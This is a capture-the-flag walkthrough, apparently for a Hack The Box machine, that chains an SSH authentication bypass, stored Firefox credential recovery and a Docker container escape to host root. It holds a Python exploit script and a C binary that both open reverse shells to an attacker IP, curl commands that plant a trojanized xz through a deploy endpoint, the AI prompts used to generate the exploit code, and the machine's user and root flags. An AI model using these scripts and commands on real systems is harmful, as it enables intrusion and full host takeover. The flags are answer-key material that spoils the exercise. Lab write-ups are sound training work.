# DoubleTake 

## Descripción
DoubleTake is an easy-difficulty Linux machine running an AI agent platform behind a Docker container. Port 22 serves SSH from an Alpine container with OpenSSH 10.6p1 compiled against musl. CVE-2026-123158 bypasses password authentication for the alpine user by sending a 300-byte password that causes musl's crypt() to return "*", matching the locked account's shadow entry. Inside the container, a saved Firefox login reveals credentials for the web application on port 80. The platform exposes a deploy endpoint that forwards archives to the Docker API's PUT /containers/{id}/archive. Docker 29.5.0 is vulnerable to CVE-2026-41567, which resolves decompression binaries from the container's overlay filesystem instead of the host's. Replacing /usr/bin/xz in the container and uploading a compressed archive through the deploy page causes the Docker daemon to execute the trojanized binary as host root.

## Proof of Concept

1. Preparar el entorno: conectar la VPN de HTB con el archivo .ovpn y tener listo el script sshole.py, que implementa el exploit de la CVE-2026-123158 contra el SSH del contenedor.

Prompt usado para generar el script: "Escribí un script en Python que se conecte por SSH a un host, pruebe iniciar sesión con el usuario alpine y un payload de 300  bytes, y al autenticarse ejecute una reverse shell por netcat hacia mi IP y puerto."

```python
import paramiko, sys, time
host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300
t = paramiko.Transport((host, 22))
t.start_client(timeout=10)
for i in range(1, 7):
    try:
        t.auth_password("alpine", pw)
        print(f"[+] attempt {i}: authenticated")
        break
    except paramiko.AuthenticationException:
        print(f"[-] attempt {i}: denied")
rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
```

![01](evidence/01.png)

2. Primer intento de ejecución sin los argumentos completos. Se confirma la IP de la interfaz tun0 con ip a para usarla como IP de callback.

![02](evidence/02.png)

3. Levantar un listener y ejecutar el exploit con los argumentos correctos: IP objetivo, IP de callback y puerto.

Payload usado: python3 sshole.py 10.129.248.123 10.10.15.24 1234

El script hace un primer intento con una contraseña normal, que es denegado, y un segundo intento con el payload de 300 bytes, que musl crypt() resuelve como "*" y coincide con el hash de la cuenta alpine bloqueada, autenticando sin conocer la contraseña real. Con la sesión SSH ya autenticada, el script envía un comando que abre una reverse shell hacia el listener. Ya en la shell (sin tty completa) se busca el archivo de credenciales guardadas de Firefox.

![03](evidence/03.png)

4. Se encuentra logins.json del perfil de Firefox dentro del home de alpine, con credenciales guardadas para guardarlas apuntando a http://172.17.0.1. El username y el password están en base64, así que se decodifican directamente.

Payload usado:
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d

Esto revela el usuario bob y la contraseña CorrectHorseBatteryStaple.

![04](evidence/04.png)

5. Con esas credenciales se hace login por SSH directamente sin necesidad del exploit obteniendo una shell interactiva completa dentro del contenedor.

Payload usado:

ssh bob@10.129.248.123

![05](evidence/05.png)

6. Se lee la flag de usuario desde el home de bob.

cat ~/user.txt

![06](evidence/06.png)

7. Las mismas credenciales guardadas en firefox también sirven para autenticarse en la aplicación web que corre en ese mismo host, la plataforma de agentes de IA que expone el panel de deploy.

![07](evidence/07.png)

8. Para la escalada se explota la CVE-2026-41567. Se escribe un xz.c malicioso que, en vez de descomprimir, ejecuta una reverse shell cuando es invocado.

Prompt usado para generar el código:

"Escribi un programa en C que levante /proc, haga chroot("/proc/1/root"), cambie a / y lance una reverse shell por /dev/tcp/10.10.15.24/4444."

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
          "bash -i >& /dev/tcp/10.10.15.24/4444 0>&1", NULL);
    return 1;
}
```

La idea de este binario es que, al ejecutarse dentro de un namespace de montaje distinto del host (como ocurre cuando el daemon de Docker lo invoca desde el overlay del contenedor), levamte /proc y haga chroot` hacia la raíz del proceso 1 (que en el host corresponde al init real) y desde ahí lance una shell interactiva hacia el listener, escapando efectivamente del contenedor y ejecutando en el contexto del host.

![08](evidence/08.png)

9. Se compila el binario de forma estática para que no dependa de librerías del contenedor destino.

gcc -static -o xz xz.c

![09](evidence/09.png)

10. Se empaqueta el binario reemplazando /usr/bin/xz y se sube al endpoint de deploy de la plataforma, indicando workspace=/ para que el archivo se extraiga directamente sobre la raíz del filesystem del contenedor, sobrescribiendo el xz legítimo. Después se prepara un segundo archivo, un .tar.xz cualquiera, que al ser procesado por el deploy forzará al daemon de Docker a invocar el binario de descompresión.

Payload usado:

mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz
cd ..
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.248.123/deploy

echo x > t && tar cf - t | xz > trigger.tar.xz

El primer deploy responde "status":"success", confirmando que el xz troyanizado quedó plantado en el overlay del contenedor.

![10](evidence/10.png)

11. Se levanta un listener para recibir la ejecución como root en el host, ya que la CVE hace que el daemon de docker (que corre en el host) termine resolviendo y ejecutando el xz del contenedor al procesar el archivo.

nc -lvnp 4444

![11](evidence/11.png)

12. Se sube el trigger.tar.xz al mismo endpoint de deploy, esta vez apuntando a workspace=/workspace para que la API de docker necesite descomprimir el archivo con xz durante el proceso de extracción.

Payload usado:

curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.248.123/deploy

La request responde con un 500 inernal server error del lado de la aplicación, pero para ese momento el binario malicioso ya fue invocado por el daemon de docker.

![12](evidence/12.png)

13. En el listener se recibe la conexión reversa, esta vez como root y en el contexto del host (hostname doubletake, distinto al contenedor Alpine).

id

![13](evidence/13.png)

14. Se lee la flag de root.

cat /root/root.txt

User flag: d0445a0097a1c5fb8f299c7e4dedb589
Root flag: 41bfaadc684df20b9c1d4e8933b6ea3d

![14](evidence/14.png)